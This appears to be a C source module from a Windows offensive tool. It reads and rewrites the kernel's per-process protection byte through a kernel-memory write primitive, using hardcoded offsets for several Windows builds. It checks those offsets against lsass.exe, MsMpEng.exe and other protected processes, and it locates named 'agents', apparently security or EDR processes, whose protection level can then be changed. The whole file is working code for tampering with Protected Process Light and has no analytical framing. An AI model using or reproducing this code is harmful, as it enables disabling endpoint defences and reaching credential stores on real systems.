#include "ft.h"

#include <string.h>

static uint32_t ft_ppl_offset_for_build(uint32_t build) {
    if (build >= 26100) return 0x5fau;
    if (build >= 19041) return 0x87au;
    if (build >= 18362) return 0x6fau;
    if (build >= 15063) return 0x6cau;
    if (build >= 10586) return 0x6c2u;
    if (build >= 10240) return 0x6aau;
    return 0;
}

static int ft_ppl_read_byte(ft_ctx* c, uint64_t ep, uint32_t offset, uint8_t* out) {
    if (!c || !out || !ep) return 0;
    return ft_km_read_bytes(c, ep + offset, out, 1) == FTR_VAL;
}

static int ft_ppl_protected_value(uint8_t value) {
    unsigned type = (unsigned)(value & 7u);
    unsigned signer = (unsigned)(value >> 4);
    return (type == 1u || type == 2u) && signer != 0u;
}

static int ft_ppl_normal_value(uint8_t value) {
    return (value & 7u) == 0u;
}

static int ft_ppl_validate(ft_ctx* c, uint32_t offset, uint32_t protected_pid) {
    static const char* names[] = {
        "smss.exe", "csrss.exe", "services.exe", "lsass.exe", "wininit.exe",
        "MsMpEng.exe", NULL
    };
    int protected_hits = 0;
    int i;

    if (protected_pid) {
        uint64_t ep = 0;
        uint8_t value = 0;
        if (ft_proc_find_by_pid(c, protected_pid, &ep) && ep &&
            ft_ppl_read_byte(c, ep, offset, &value) &&
            ft_ppl_protected_value(value)) {
            protected_hits++;
        }
    }
    for (i = 0; names[i]; i++) {
        uint32_t pid = 0;
        uint64_t ep = 0;
        uint8_t value = 0;
        if (!ft_proc_find_by_name(c, names[i], &pid) || !pid) continue;
        if (!ft_proc_find_by_pid(c, pid, &ep) || !ep) continue;
        if (!ft_ppl_read_byte(c, ep, offset, &value)) return 0;
        if (ft_ppl_protected_value(value)) protected_hits++;
    }
    if (protected_hits < 2) return 0;

    {
        uint64_t self_ep = 0;
        uint8_t value = 0;
        uint32_t self_pid = ft_proc_self_pid();
        if (!ft_proc_find_by_pid(c, self_pid, &self_ep) || !self_ep) return 0;
        if (!ft_ppl_read_byte(c, self_ep, offset, &value)) return 0;
        if (!ft_ppl_normal_value(value)) return 0;
    }
    return 1;
}

int ft_ppl_find_agents(ft_ctx* c, const char* const* names, int n,
                       uint32_t* pids, int max) {
    int i;
    int found = 0;
    if (!c || !names || !pids || n <= 0 || max <= 0) return 0;
    for (i = 0; i < n && found < max; i++) {
        uint32_t pid = 0;
        if (!ft_proc_find_by_name(c, names[i], &pid) || !pid) continue;
        pids[found++] = pid;
    }
    return found;
}

int ft_ppl_offset(ft_ctx* c, uint32_t protected_pid, uint32_t* out_offset) {
    uint32_t offset;
    if (!c || !out_offset) return 0;
    *out_offset = 0;
    offset = ft_ppl_offset_for_build(c->build);
    if (offset == 0) return 0;
    if (!ft_ppl_validate(c, offset, protected_pid)) return 0;
    *out_offset = offset;
    return 1;
}

int ft_ppl_level(ft_ctx* c, uint32_t pid, uint32_t offset, uint32_t* level) {
    uint64_t ep = 0;
    uint8_t value = 0;
    if (!c || !level || !offset) return 0;
    if (!ft_proc_find_by_pid(c, pid, &ep) || !ep) return 0;
    if (!ft_ppl_read_byte(c, ep, offset, &value)) return 0;
    *level = (uint32_t)(value & 7u);
    return 1;
}

int ft_ppl_set(ft_ctx* c, uint32_t pid, uint32_t offset, uint32_t level) {
    uint64_t ep = 0;
    uint8_t cur = 0;
    uint8_t next = 0;
    uint8_t after = 0;

    if (!c || !offset) return 0;
    if (!ft_proc_find_by_pid(c, pid, &ep) || !ep) return 0;
    if (!ft_ppl_read_byte(c, ep, offset, &cur)) return 0;
    next = (uint8_t)((cur & ~7u) | (level & 7u));
    if (next == cur) return 1;
    if (ft_km_write(c, ep + offset, &next, 1) != 1) return 0;
    if (!ft_ppl_read_byte(c, ep, offset, &after)) return 0;
    return after == next;
}
